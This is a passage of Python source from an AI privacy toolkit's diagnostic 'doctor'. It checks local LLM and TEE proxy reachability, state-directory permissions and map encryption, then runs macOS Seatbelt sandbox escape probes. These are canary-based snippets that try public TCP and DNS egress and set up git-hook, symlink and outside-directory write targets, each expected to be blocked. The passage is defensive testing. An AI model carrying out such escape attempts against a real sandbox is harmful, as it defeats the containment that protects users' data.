                    return "info", f"Local LLM reachable at {root}{path} (HTTP {code})."
        except urllib.error.HTTPError as http_err:
            code = http_err.code
            try:
                http_err.close()
            except Exception:
                pass
            if code == 503:
                return "info", f"Local LLM at {root}{path} is loading (HTTP 503)."
        except Exception:
            continue
    return "info", f"Local LLM offline or unreachable at {root} (optional when using masked frontier)."


def _probe_local_tee_proxy_readonly(
    tee_provider: str,
    tee_proxy_url: str,
    *,
    timeout_s: float = DEFAULT_TEE_PROXY_PROBE_TIMEOUT_S,
) -> tuple[DiagnosticStatus, str, str]:
    """Read-only loopback/Tailscale probe of `GET <tee_proxy_url>/models` for local E2EE TEE proxies."""
    prov = str(tee_provider or "").strip().lower()
    cleaned = (tee_proxy_url or "").strip()
    if not cleaned:
        return (
            "warn",
            f"Local E2EE TEE proxy ({prov}) URL is not configured.",
            "Configure a loopback or Tailscale tee_proxy_url.",
        )
    try:
        base_url, models_url = normalize_local_tee_proxy_endpoint(
            cleaned,
            "/models",
            prov,
            allow_tailscale=True,
        )
    except (EgressBlockedError, ContractValidationError, ValueError) as exc:
        return (
            "warn",
            f"Configured local TEE proxy URL ({prov}) rejected by loopback/Tailscale guard.",
            sanitize_audit_text(str(exc), max_length=160),
        )

    start_hint = tee_proxy_startup_hint(prov, base_url)
    opener = build_safe_opener()
    req = urllib.request.Request(
        models_url,
        method="GET",
        headers={"Accept": "application/json"},
    )
    try:
        with opener.open(req, timeout=timeout_s) as resp:
            resp.read(_MAX_LLM_PROBE_BYTES)
            code = int(getattr(resp, "status", 200))
            if 200 <= code < 300:
                return (
                    "pass",
                    f"Local E2EE TEE proxy ({prov}) reachable at {models_url} (HTTP {code}).",
                    "",
                )
            return (
                "warn",
                f"Local E2EE TEE proxy ({prov}) returned HTTP {code} at {models_url}.",
                start_hint,
            )
    except EgressBlockedError:
        return (
            "warn",
            f"Local E2EE TEE proxy ({prov}) at {models_url} returned a blocked HTTP redirect.",
            f"Fail-closed redirect guard blocked HTTP 3xx redirect. {start_hint}",
        )
    except urllib.error.HTTPError as http_err:
        code = int(http_err.code)
        try:
            http_err.close()
        except Exception:
            pass
        if code in (401, 403):
            return (
                "pass",
                f"Local E2EE TEE proxy ({prov}) listening at {models_url} (HTTP {code}; API key required).",
                "",
            )
        return (
            "warn",
            f"Local E2EE TEE proxy ({prov}) returned HTTP {code} at {models_url}.",
            start_hint,
        )
    except (http.client.HTTPException, urllib.error.URLError, TimeoutError, OSError):
        return (
            "warn",
            f"Local E2EE TEE proxy ({prov}) is not running at {models_url}.",
            start_hint,
        )


# ---------------------------------------------------------------------------
# Wall 3 Host & Sandbox Escape Doctor (`run_environment_doctor`)
# ---------------------------------------------------------------------------


def run_environment_doctor(
    *,
    state_dir: Path | str | None = None,
    skip_sandbox: bool = False,
    sandbox_runner: SandboxRunnerFn | None = None,
    probe_timeout_s: float = DEFAULT_SANDBOX_PROBE_TIMEOUT_S,
    local_llm_timeout_s: float = DEFAULT_LOCAL_LLM_PROBE_TIMEOUT_S,
    tee_proxy_timeout_s: float = DEFAULT_TEE_PROXY_PROBE_TIMEOUT_S,
    home_dir: Path | str | None = None,
    platform_name: str | None = None,
    sandbox_exec_path: str | None = None,
) -> DoctorReport:
    """Run read-only host readiness checks and live Wall 3 OS sandbox escape probes.

    Strictly read-only on user configuration and state directories (never creates or
    modifies user files; never invokes Apple Events, `/usr/bin/security`, or `/usr/bin/open`).
    Creates only ephemeral scratch temp dirs/sockets cleaned up in `finally:`.
    """
    if (
        isinstance(probe_timeout_s, bool)
        or not isinstance(probe_timeout_s, (int, float))
        or not math.isfinite(float(probe_timeout_s))
        or float(probe_timeout_s) <= 0.0
        or float(probe_timeout_s) > 10.0
    ):
        raise DiagnosticsError("probe_timeout_s must be a finite number in (0, 10].")
    if (
        isinstance(local_llm_timeout_s, bool)
        or not isinstance(local_llm_timeout_s, (int, float))
        or not math.isfinite(float(local_llm_timeout_s))
        or float(local_llm_timeout_s) <= 0.0
    ):
        raise DiagnosticsError("local_llm_timeout_s must be a finite positive number.")
    if (
        isinstance(tee_proxy_timeout_s, bool)
        or not isinstance(tee_proxy_timeout_s, (int, float))
        or not math.isfinite(float(tee_proxy_timeout_s))
        or float(tee_proxy_timeout_s) <= 0.0
    ):
        raise DiagnosticsError("tee_proxy_timeout_s must be a finite positive number.")

    started_all = time.monotonic()
    eff_platform = platform_name if platform_name is not None else sys.platform
    eff_home = Path(home_dir).expanduser() if home_dir is not None else Path.home()
    eff_state_dir = (
        Path(state_dir).expanduser()
        if state_dir is not None
        else eff_home / ".local/state/ai-privacy-kit"
    )
    eff_sandbox_bin = (
        sandbox_exec_path
        if sandbox_exec_path is not None
        else (
            "/usr/bin/sandbox-exec"
            if os.path.isfile("/usr/bin/sandbox-exec") and os.access("/usr/bin/sandbox-exec", os.X_OK)
            else shutil.which("sandbox-exec")
        )
    )

    checks: list[DiagnosticCheck] = []

    # ------------------------------------------------------------------
    # 1. Host runtime & OS sandbox backend checks
    # ------------------------------------------------------------------
    t0 = time.monotonic()
    py_ok = sys.version_info >= (3, 11)
    py_ver = f"{sys.version_info.major}.{sys.version_info.minor}.{sys.version_info.micro}"
    checks.append(
        DiagnosticCheck(
            id="python-runtime",
            status="pass" if py_ok else "fail",
            category="host",
            summary=f"Python {py_ver} on {platform.system()} ({platform.machine()}).",
            detail="" if py_ok else "Python 3.11+ is required.",
            duration_ms=(time.monotonic() - t0) * 1000.0,
        )
    )

    t0 = time.monotonic()
    seatbelt_available = eff_platform == "darwin" and bool(eff_sandbox_bin) and os.path.isfile(str(eff_sandbox_bin))
    if seatbelt_available:
        checks.append(
            DiagnosticCheck(
                id="sandbox-backend",
                status="pass",
                category="host",
                summary=f"Active OS sandbox backend: macOS Seatbelt ({eff_sandbox_bin}).",
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )
    else:
        checks.append(
            DiagnosticCheck(
                id="sandbox-backend",
                status="warn",
                category="host",
                summary=f"macOS Seatbelt sandbox-exec unavailable on platform {eff_platform!r}.",
                detail="Wall 3 Masked Mirror sandbox requires macOS /usr/bin/sandbox-exec.",
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )

    # ------------------------------------------------------------------
    # 2. Read-only state_dir & Control Center config checks (`os.lstat`)
    # ------------------------------------------------------------------
    t0 = time.monotonic()
    state_exists = False
    state_counts = {
        "encrypted_maps": 0,
        "plaintext_maps": 0,
        "encrypted_seeds": 0,
        "plaintext_seeds": 0,
        "inspected_entries": 0,
    }
    symlink_issues: list[str] = []
    mode_issues: list[str] = []

    try:
        st_root = os.lstat(eff_state_dir)
        state_exists = True
    except FileNotFoundError:
        st_root = None
    except OSError as exc:
        st_root = None
        checks.append(
            DiagnosticCheck(
                id="state-dir-permissions",
                status="fail",
                category="config",
                summary="Failed to inspect state directory safely.",
                detail=sanitize_audit_text(str(exc), max_length=180),
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )

    if st_root is not None:
        if stat.S_ISLNK(st_root.st_mode) or not stat.S_ISDIR(st_root.st_mode):
            checks.append(
                DiagnosticCheck(
                    id="state-dir-permissions",
                    status="fail",
                    category="config",
                    summary="State directory is a symlink or non-directory (refused).",
                    detail="State directory must be a real 0700 directory with zero symlinks.",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        else:
            state_counts, symlink_issues, mode_issues = _scan_state_dir_readonly(eff_state_dir)
            if symlink_issues or mode_issues:
                parts: list[str] = []
                if symlink_issues:
                    parts.append(f"symlinks={len(symlink_issues)}")
                if mode_issues:
                    parts.append(f"loose_modes={', '.join(mode_issues[:5])}")
                checks.append(
                    DiagnosticCheck(
                        id="state-dir-permissions",
                        status="fail",
                        category="config",
                        summary="State directory permission or symlink hygiene violation.",
                        detail=sanitize_audit_text("; ".join(parts), max_length=200),
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
            else:
                checks.append(
                    DiagnosticCheck(
                        id="state-dir-permissions",
                        status="pass",
                        category="config",
                        summary=f"State directory verified read-only (0700 dir, 0600 files, 0 symlinks; {state_counts['inspected_entries']} entries).",
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
    elif not any(c.id == "state-dir-permissions" for c in checks):
        checks.append(
            DiagnosticCheck(
                id="state-dir-permissions",
                status="info",
                category="config",
                summary="State directory does not exist yet (read-only check; nothing created).",
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )

    # Read-only Control Center settings inspection
    t0 = time.monotonic()
    loaded_settings: ControlCenterSettings | None = None
    settings_path = eff_state_dir / "control-center.json"
    try:
        st_cfg = os.lstat(settings_path)
    except FileNotFoundError:
        st_cfg = None
    except OSError as exc:
        st_cfg = None
        checks.append(
            DiagnosticCheck(
                id="control-center-settings",
                status="fail",
                category="config",
                summary="Unable to inspect control-center.json.",
                detail=sanitize_audit_text(str(exc), max_length=180),
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )

    if st_cfg is not None:
        if stat.S_ISLNK(st_cfg.st_mode) or not stat.S_ISREG(st_cfg.st_mode):
            checks.append(
                DiagnosticCheck(
                    id="control-center-settings",
                    status="fail",
                    category="config",
                    summary="control-center.json is a symlink or non-regular file.",
                    detail="Refusing symlink or non-regular Control Center settings file.",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        elif stat.S_IMODE(st_cfg.st_mode) & 0o077 != 0:
            checks.append(
                DiagnosticCheck(
                    id="control-center-settings",
                    status="fail",
                    category="config",
                    summary=f"control-center.json has loose permissions ({oct(stat.S_IMODE(st_cfg.st_mode))}); expected 0600.",
                    detail="Restrict control-center.json permissions to owner-only 0600.",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        else:
            try:
                loaded_settings = ControlCenterStore(path=settings_path, load_existing=True).get()
                checks.append(
                    DiagnosticCheck(
                        id="control-center-settings",
                        status="pass",
                        category="config",
                        summary=(
                            f"Control Center config valid (0600, engine={loaded_settings.default_engine}, "
                            f"private_files={loaded_settings.private_files_mode}, lane={loaded_settings.execution_lane}, "
                            f"encrypt_maps={loaded_settings.encrypt_pseudonym_maps})."
                        ),
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
            except Exception as exc:
                checks.append(
                    DiagnosticCheck(
                        id="control-center-settings",
                        status="fail",
                        category="config",
                        summary="Control Center config failed schema validation.",
                        detail=sanitize_audit_text(f"{type(exc).__name__}: {exc}", max_length=180),
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
    elif not any(c.id == "control-center-settings" for c in checks):
        default_s = ControlCenterSettings()
        checks.append(
            DiagnosticCheck(
                id="control-center-settings",
                status="info",
                category="config",
                summary=(
                    f"No persisted control-center.json; using defaults "
                    f"(engine={default_s.default_engine}, encrypt_maps={default_s.encrypt_pseudonym_maps})."
                ),
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )

    # ------------------------------------------------------------------
    # 3. Restore-map & seed encryption status
    # ------------------------------------------------------------------
    t0 = time.monotonic()
    enc_cap = detect_pseudonym_encryption_capability()
    crypto_installed = bool(enc_cap["cryptography_available"])
    ks_backend = str(enc_cap["keystore_backend"])
    auto_encrypt_avail = bool(enc_cap["encryption_available"])
    configured_encrypt: bool | None = (
        bool(loaded_settings.encrypt_pseudonym_maps) if loaded_settings is not None else None
    )
    config_state = (
        "enabled"
        if configured_encrypt is True
        else ("disabled" if configured_encrypt is False else "unset")
    )
    enc_maps = state_counts["encrypted_maps"]
    plain_maps = state_counts["plaintext_maps"]
    enc_seeds = state_counts["encrypted_seeds"]
    plain_seeds = state_counts["plaintext_seeds"]
    enc_detail = (
        f"cryptography={'installed' if crypto_installed else 'missing'}, "
        f"keystore={ks_backend}, config_encrypt_pseudonym_maps={config_state}, "
        f"auto_encrypt_default={auto_encrypt_avail}, "
        f"pseudonym_maps(enc={enc_maps}, plain_0600={plain_maps}), "
        f"seeded_entities(enc={enc_seeds}, plain_0600={plain_seeds})"
    )
    if auto_encrypt_avail:
        if configured_encrypt is False:
            if plain_maps > 0 or plain_seeds > 0:
                checks.append(
                    DiagnosticCheck(
                        id="restore-map-encryption",
                        status="warn",
                        category="encryption",
                        summary=(
                            f"AES-256-GCM encryption is available (keystore={ks_backend}), "
                            "but disabled in control-center.json; plaintext 0600 map/seed file(s) on disk."
                        ),
                        detail=enc_detail,
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
            else:
                checks.append(
                    DiagnosticCheck(
                        id="restore-map-encryption",
                        status="info",
                        category="encryption",
                        summary=(
                            f"AES-256-GCM encryption is available (keystore={ks_backend}), "
                            "but currently disabled in control-center.json (plaintext 0600 mode)."
                        ),
                        detail=enc_detail,
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
        else:
            mode_phrase = "enabled" if configured_encrypt is True else "auto-enabled"
            if plain_maps > 0 or plain_seeds > 0:
                checks.append(
                    DiagnosticCheck(
                        id="restore-map-encryption",
                        status="warn",
                        category="encryption",
                        summary=f"AES-256-GCM encryption {mode_phrase}, but plaintext 0600 map/seed file(s) still present.",
                        detail=enc_detail,
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
            else:
                checks.append(
                    DiagnosticCheck(
                        id="restore-map-encryption",
                        status="pass",
                        category="encryption",
                        summary=f"AES-256-GCM encryption available and {mode_phrase} (keystore={ks_backend}).",
                        detail=enc_detail,
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
    elif configured_encrypt is True:
        checks.append(
            DiagnosticCheck(
                id="restore-map-encryption",
                status="warn",
                category="encryption",
                summary=(
                    "encrypt_pseudonym_maps is enabled in control-center.json, "
                    "but optional 'cryptography' or OS keystore is unavailable."
                ),
                detail=enc_detail,
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )
    else:
        checks.append(
            DiagnosticCheck(
                id="restore-map-encryption",
                status="warn" if (plain_maps > 0 or plain_seeds > 0) else "info",
                category="encryption",
                summary=(
                    "Plaintext 0600 fallback active (optional 'cryptography' or OS keystore unavailable)."
                ),
                detail=enc_detail,
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )

    # ------------------------------------------------------------------
    # 4. Optional Capabilities (`info`, never fail exit code)
    # ------------------------------------------------------------------
    t0 = time.monotonic()
    checks.append(
        DiagnosticCheck(
            id="capability-cryptography",
            status="info",
            category="capabilities",
            summary=(
                "Optional cryptography (AES-256-GCM) is installed."
                if crypto_installed
                else "Optional cryptography is not installed (using zero-dependency 0600 plaintext fallback)."
            ),
            duration_ms=(time.monotonic() - t0) * 1000.0,
        )
    )

    t0 = time.monotonic()
    has_newmean = _has_module_spec("newmean_pii")
    has_gliner = _has_module_spec("gliner")
    checks.append(
        DiagnosticCheck(
            id="capability-ner-backends",
            status="info",
            category="capabilities",
            summary=(
                f"NER backends: stdlib=available, newmean_pii={'installed' if has_newmean else 'absent'}, "
                f"gliner={'installed' if has_gliner else 'absent'}."
            ),
            duration_ms=(time.monotonic() - t0) * 1000.0,
        )
    )

    t0 = time.monotonic()
    tesseract_bin = shutil.which("tesseract")
    checks.append(
        DiagnosticCheck(
            id="capability-tesseract",
            status="info",
            category="capabilities",
            summary=(
                f"Local OCR tesseract available ({tesseract_bin})."
                if tesseract_bin
                else "Optional tesseract OCR binary not found on PATH."
            ),
            duration_ms=(time.monotonic() - t0) * 1000.0,
        )
    )

    t0 = time.monotonic()
    configured_llm_url = (
        loaded_settings.local_chat_url if loaded_settings is not None else DEFAULT_LOCAL_CHAT_URL
    )
    llm_status, llm_summary = _probe_local_llm_readonly(
        configured_llm_url,
        timeout_s=float(local_llm_timeout_s),
    )
    checks.append(
        DiagnosticCheck(
            id="capability-local-llm",
            status=llm_status,
            category="capabilities",
            summary=llm_summary,
            duration_ms=(time.monotonic() - t0) * 1000.0,
        )
    )

    if (
        loaded_settings is not None
        and (
            loaded_settings.openweight_zdr_enabled
            or loaded_settings.default_engine == "tee_or_zdr"
            or loaded_settings.private_files_mode == "tee_or_zdr"
        )
        and loaded_settings.tee_provider in LOCAL_TEE_PROXY_PROVIDERS
    ):
        t0 = time.monotonic()
        tee_status, tee_summary, tee_detail = _probe_local_tee_proxy_readonly(
            loaded_settings.tee_provider,
            loaded_settings.tee_proxy_url,
            timeout_s=float(tee_proxy_timeout_s),
        )
        checks.append(
            DiagnosticCheck(
                id="tee-proxy-reachability",
                status=tee_status,
                category="capabilities",
                summary=tee_summary,
                detail=tee_detail,
                duration_ms=(time.monotonic() - t0) * 1000.0,
            )
        )

    # ------------------------------------------------------------------
    # 5. Live Wall 3 Sandbox Escape Probes (2 controls + 12 blocked)
    # ------------------------------------------------------------------
    if skip_sandbox:
        for pid in (*DOCTOR_CONTROL_PROBE_IDS, *DOCTOR_BLOCKED_PROBE_IDS):
            checks.append(
                DiagnosticCheck(
                    id=pid,
                    status="skipped",
                    category="sandbox_control" if pid in DOCTOR_CONTROL_PROBE_IDS else "sandbox_probe",
                    summary="Skipped via --skip-sandbox.",
                    expect="allowed" if pid in DOCTOR_CONTROL_PROBE_IDS else "blocked",
                )
            )
    elif sandbox_runner is None and not seatbelt_available:
        for pid in (*DOCTOR_CONTROL_PROBE_IDS, *DOCTOR_BLOCKED_PROBE_IDS):
            checks.append(
                DiagnosticCheck(
                    id=pid,
                    status="skipped",
                    category="sandbox_control" if pid in DOCTOR_CONTROL_PROBE_IDS else "sandbox_probe",
                    summary=f"Skipped: Seatbelt sandbox-exec unavailable on {eff_platform!r}.",
                    expect="allowed" if pid in DOCTOR_CONTROL_PROBE_IDS else "blocked",
                )
            )
    else:
        runner: SandboxRunnerFn = sandbox_runner if sandbox_runner is not None else run_in_masked_sandbox
        live_runner = sandbox_runner is None
        checks.extend(
            _run_wall3_sandbox_probes(
                runner=runner,
                live_runner=live_runner,
                probe_timeout_s=float(probe_timeout_s),
                home_dir=eff_home,
                platform_name=eff_platform,
            )
        )

    failed_count = sum(1 for c in checks if c.status == "fail")
    warn_count = sum(1 for c in checks if c.status == "warn")
    skipped_count = sum(1 for c in checks if c.status == "skipped")
    return DoctorReport(
        ok=(failed_count == 0),
        checks=tuple(checks),
        failed_count=failed_count,
        warn_count=warn_count,
        skipped_count=skipped_count,
        duration_ms=(time.monotonic() - started_all) * 1000.0,
    )


@contextlib.contextmanager
def _temporary_env_var(key: str, value: str) -> Iterator[None]:
    prev = os.environ.get(key)
    os.environ[key] = value
    try:
        yield
    finally:
        if prev is None:
            os.environ.pop(key, None)
        else:
            os.environ[key] = prev


def _is_path_inside_dir(path_str: str, base_dir: str) -> bool:
    if not path_str or not base_dir:
        return False
    try:
        return os.path.commonpath([path_str, base_dir]) == base_dir
    except ValueError:
        return False


_TRUSTED_SANDBOX_PROBE_PYTHONS: tuple[str, ...] = (
    "/opt/homebrew/bin/python3",
    "/usr/local/bin/python3",
    "/Library/Frameworks/Python.framework/Versions/Current/bin/python3",
    "/usr/bin/python3",
)


def _resolve_sandbox_probe_python(
    python_executable: str | None = None,
    *,
    home_dir: Path | None = None,
) -> str:
    """Resolve a real Python interpreter outside ``$HOME`` for pure-stdlib Seatbelt probes.

    Virtualenvs under ``$HOME`` (``uv tool``, ``pipx``, ``~/.local/venvs/...``) point
    ``sys.executable`` inside ``$HOME``, which macOS Seatbelt ``(deny default)`` rightly
    denies (exit 71 / ``EX_OSERR``). Probes only run stdlib snippets, so resolve the real
    interpreter binary outside ``$HOME`` without weakening the Seatbelt profile or trusting
    ``PATH``.
    """
    try:
        eff_home = os.path.realpath(str(home_dir if home_dir is not None else Path.home()))
    except Exception:
        eff_home = ""

    candidates: list[str] = []
    if python_executable:
        candidates.append(str(python_executable))
    base_exec = getattr(sys, "_base_executable", "") or ""
    if base_exec:
        candidates.append(str(base_exec))
    if sys.executable:
        candidates.append(str(sys.executable))
    candidates.extend(_TRUSTED_SANDBOX_PROBE_PYTHONS)

    seen: set[str] = set()
    for cand in candidates:
        if not cand:
            continue
        try:
            real = os.path.realpath(cand)
        except OSError:
            continue
        if not real or real in seen:
            continue
        seen.add(real)
        if _is_path_inside_dir(real, eff_home):
            continue
        try:
            st = os.lstat(real)
        except OSError:
            continue
        if (st.st_mode & 0o002) != 0:
            continue
        if stat.S_ISREG(st.st_mode) and os.access(real, os.X_OK):
            return real

    return str(python_executable or sys.executable)


def _run_wall3_sandbox_probes(
    *,
    runner: SandboxRunnerFn,
    live_runner: bool,
    probe_timeout_s: float,
    home_dir: Path,
    platform_name: str,
) -> list[DiagnosticCheck]:
    """Execute 2 positive control probes and 12 blocked escape probes inside an ephemeral sandbox."""
    results: list[DiagnosticCheck] = []
    probe_python = _resolve_sandbox_probe_python(home_dir=home_dir)
    mirror_read_token = f"MIRROR_CTRL_{secrets.token_hex(8)}"
    mirror_write_token = f"MIRROR_WRITE_{secrets.token_hex(8)}"
    src_secret_token = f"SRC_CANARY_{secrets.token_hex(8)}"
    state_secret_token = f"STATE_CANARY_{secrets.token_hex(8)}"
    env_secret_token = f"ENV_CANARY_{secrets.token_hex(12)}"
    scratch_canaries = (
        mirror_read_token,
        mirror_write_token,
        src_secret_token,
        state_secret_token,
        env_secret_token,
    )

    with contextlib.ExitStack() as stack:
        td = stack.enter_context(tempfile.TemporaryDirectory(prefix="apk-doctor-"))
        root = Path(os.path.realpath(td))
        mirror_root = root / "mirror"
        source_root = root / "source"
        scratch_state_dir = root / "state"
        outside_dir = root / "outside"
        for d in (mirror_root, source_root, scratch_state_dir, outside_dir):
            _mkdir_private(d)

        # Prepare mirror/.git/hooks + .git/config and canary files
        _mkdir_private(mirror_root / ".git")
        _mkdir_private(mirror_root / ".git" / "hooks")
        _write_private_file(mirror_root / ".git" / "config", "[core]\n\trepositoryformatversion = 0\n")
        _write_private_file(mirror_root / "control_read.txt", mirror_read_token + "\n")
        source_canary = source_root / "private_canary.txt"
        _write_private_file(source_canary, src_secret_token + "\n")
        state_canary = scratch_state_dir / ProjectPseudonymStore.FILENAME
        _write_private_file(state_canary, json.dumps({"canary": state_secret_token}) + "\n")

        cfg = ProjectMirrorConfig(
            project_id="doctor-sandbox-probe",
            source_root=source_root,
            mirror_root=mirror_root,
            state_dir=scratch_state_dir,
            profile="code",
        )

        # Unique /tmp escape targets registered on ExitStack before creating listeners/probes
        tmp_escape_dir = Path("/private/tmp") if os.path.isdir("/private/tmp") else Path(tempfile.gettempdir())
        outside_tmp_target = tmp_escape_dir / f"apk-doctor-outside-{secrets.token_hex(8)}.tmp"
        outside_parent_target = outside_dir / "escape_write.txt"
        git_hook_target = mirror_root / ".git" / "hooks" / "pre-commit"
        symlink_target = mirror_root / "escape_link.txt"

        def _cleanup_escape_targets() -> None:
            for p in (outside_tmp_target, outside_parent_target, git_hook_target, symlink_target):
                try:
                    p.unlink()
                except OSError:
                    pass

        stack.callback(_cleanup_escape_targets)

        # Start ephemeral loopback TCP listener (all resources managed via ExitStack)
        tcp_sock = stack.enter_context(socket.socket(socket.AF_INET, socket.SOCK_STREAM))
        tcp_sock.bind(("127.0.0.1", 0))
        tcp_sock.listen(2)
        tcp_port = int(tcp_sock.getsockname()[1])
        tcp_listener = _EphemeralAcceptListener(tcp_sock)
        stack.callback(tcp_listener.close)
        tcp_listener.start()

        # Start ephemeral Unix domain socket listener outside mirror_root
        uds_base = "/private/tmp" if os.path.isdir("/private/tmp") else None
        uds_dir_name = stack.enter_context(tempfile.TemporaryDirectory(prefix="apkd-", dir=uds_base))
        uds_path = os.path.join(os.path.realpath(uds_dir_name), "d.sock")
        uds_sock = stack.enter_context(socket.socket(socket.AF_UNIX, socket.SOCK_STREAM))
        uds_sock.bind(uds_path)
        uds_sock.listen(2)
        uds_listener = _EphemeralAcceptListener(uds_sock)
        stack.callback(uds_listener.close)
        uds_listener.start()

        def _invoke_probe(cmd: Sequence[str]) -> tuple[SandboxRunResult | None, Exception | None]:
            try:
                res = runner(
                    list(cmd),
                    config=cfg,
                    deny_paths=(outside_dir,),
                    timeout_s=probe_timeout_s,
                    allow_network=False,
                )
                return res, None
            except Exception as exc:
                return None, exc

        # --- Positive Control 1: control-read-mirror ---
        t0 = time.monotonic()
        ctrl_read_code = (
            "import sys\n"
            "data = open('control_read.txt', encoding='utf-8').read()\n"
            f"if {mirror_read_token!r} in data:\n"
            f"    print({CANARY_REACHED_MARKER!r})\n"
            "    sys.exit(0)\n"
            "sys.exit(1)\n"
        )
        res, err = _invoke_probe([probe_python, "-c", ctrl_read_code])
        if err is not None:
            results.append(
                DiagnosticCheck(
                    id="control-read-mirror",
                    status="fail",
                    category="sandbox_control",
                    expect="allowed",
                    summary="Positive control failed: sandbox runner raised an error.",
                    detail=_scrub_diagnostic_detail(f"{type(err).__name__}: {err}", scratch_canaries),
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        elif res is not None and (not res.timed_out) and res.returncode == 0 and CANARY_REACHED_MARKER in res.stdout:
            results.append(
                DiagnosticCheck(
                    id="control-read-mirror",
                    status="pass",
                    category="sandbox_control",
                    expect="allowed",
                    summary="Sandboxed process read scratch canary inside mirror_root as expected.",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        else:
            rc = res.returncode if res is not None else -1
            timed_out = bool(res.timed_out) if res is not None else False
            results.append(
                DiagnosticCheck(
                    id="control-read-mirror",
                    status="fail",
                    category="sandbox_control",
                    expect="allowed",
                    summary="Positive control failed: sandboxed process could not read mirror_root.",
                    detail=f"returncode={rc}, timed_out={timed_out}",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )

        # --- Positive Control 2: control-write-mirror ---
        t0 = time.monotonic()
        ctrl_write_path = mirror_root / "control_write.txt"
        ctrl_write_code = (
            "with open('control_write.txt', 'w', encoding='utf-8') as fh:\n"
            f"    fh.write({mirror_write_token!r})\n"
            f"print({CANARY_REACHED_MARKER!r})\n"
        )
        res, err = _invoke_probe([probe_python, "-c", ctrl_write_code])
        disk_ok = True
        if live_runner:
            disk_ok = (
                ctrl_write_path.is_file()
                and mirror_write_token in ctrl_write_path.read_text(encoding="utf-8", errors="replace")
            )
        if err is not None:
            results.append(
                DiagnosticCheck(
                    id="control-write-mirror",
                    status="fail",
                    category="sandbox_control",
                    expect="allowed",
                    summary="Positive control failed: sandbox runner raised an error.",
                    detail=_scrub_diagnostic_detail(f"{type(err).__name__}: {err}", scratch_canaries),
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        elif (
            res is not None
            and (not res.timed_out)
            and res.returncode == 0
            and CANARY_REACHED_MARKER in res.stdout
            and disk_ok
        ):
            results.append(
                DiagnosticCheck(
                    id="control-write-mirror",
                    status="pass",
                    category="sandbox_control",
                    expect="allowed",
                    summary="Sandboxed process wrote scratch file inside mirror_root as expected.",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        else:
            rc = res.returncode if res is not None else -1
            timed_out = bool(res.timed_out) if res is not None else False
            results.append(
                DiagnosticCheck(
                    id="control-write-mirror",
                    status="fail",
                    category="sandbox_control",
                    expect="allowed",
                    summary="Positive control failed: sandboxed process could not write inside mirror_root.",
                    detail=f"returncode={rc}, timed_out={timed_out}, disk_verified={disk_ok}",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )

        def _record_blocked_probe(
            probe_id: str,
            ok_summary: str,
            fail_summary: str,
            res_obj: SandboxRunResult | None,
            exc_obj: Exception | None,
            elapsed_ms: float,
            *,
            extra_escape: bool = False,
            extra_detail: str = "",
            require_eperm_marker: bool = False,
        ) -> None:
            if exc_obj is not None:
                results.append(
                    DiagnosticCheck(
                        id=probe_id,
                        status="fail",
                        category="sandbox_probe",
                        expect="blocked",
                        summary=f"{fail_summary} (sandbox runner error).",
                        detail=_scrub_diagnostic_detail(f"{type(exc_obj).__name__}: {exc_obj}", scratch_canaries),
                        duration_ms=elapsed_ms,
                    )
                )
                return
            assert res_obj is not None
            stdout_txt = res_obj.stdout or ""
            stderr_txt = res_obj.stderr or ""
            leaked_marker = (
                CANARY_REACHED_MARKER in stdout_txt
                or CANARY_REACHED_MARKER in stderr_txt
            )
            has_eperm_marker = BLOCKED_EPERM_MARKER in stdout_txt
            eperm_ok = (not require_eperm_marker) or has_eperm_marker
            blocked_cleanly = (
                (not res_obj.timed_out)
                and (not leaked_marker)
                and (not extra_escape)
                and res_obj.returncode != 0
                and eperm_ok
            )
            if blocked_cleanly:
                results.append(
                    DiagnosticCheck(
                        id=probe_id,
                        status="pass",
                        category="sandbox_probe",
                        expect="blocked",
                        summary=ok_summary,
                        duration_ms=elapsed_ms,
                    )
                )
            else:
                detail_bits = [
                    f"returncode={res_obj.returncode}",
                    f"timed_out={res_obj.timed_out}",
                    f"canary_reached={leaked_marker}",
                ]
                if require_eperm_marker:
                    detail_bits.append(f"eperm_marker={has_eperm_marker}")
                if extra_escape:
                    detail_bits.append(extra_detail or "escape_side_effect_observed=True")
                results.append(
                    DiagnosticCheck(
                        id=probe_id,
                        status="fail",
                        category="sandbox_probe",
                        expect="blocked",
                        summary=fail_summary,
                        detail=", ".join(detail_bits),
                        duration_ms=elapsed_ms,
                    )
                )

        # --- Blocked Probe 1: net-tcp-public ---
        t0 = time.monotonic()
        code = (
            "import socket\n"
            "s = socket.create_connection(('1.1.1.1', 443), timeout=1.0)\n"
            "s.close()\n"
            f"print({CANARY_REACHED_MARKER!r})\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        _record_blocked_probe(
            "net-tcp-public",
            "Public TCP connect (1.1.1.1:443) blocked by OS sandbox.",
            "ESCAPE: Public TCP connect succeeded or did not fail closed.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
        )

        # --- Blocked Probe 2: net-dns ---
        t0 = time.monotonic()
        code = (
            "import socket\n"
            "socket.setdefaulttimeout(1.0)\n"
            "socket.getaddrinfo('example.com', 443)\n"
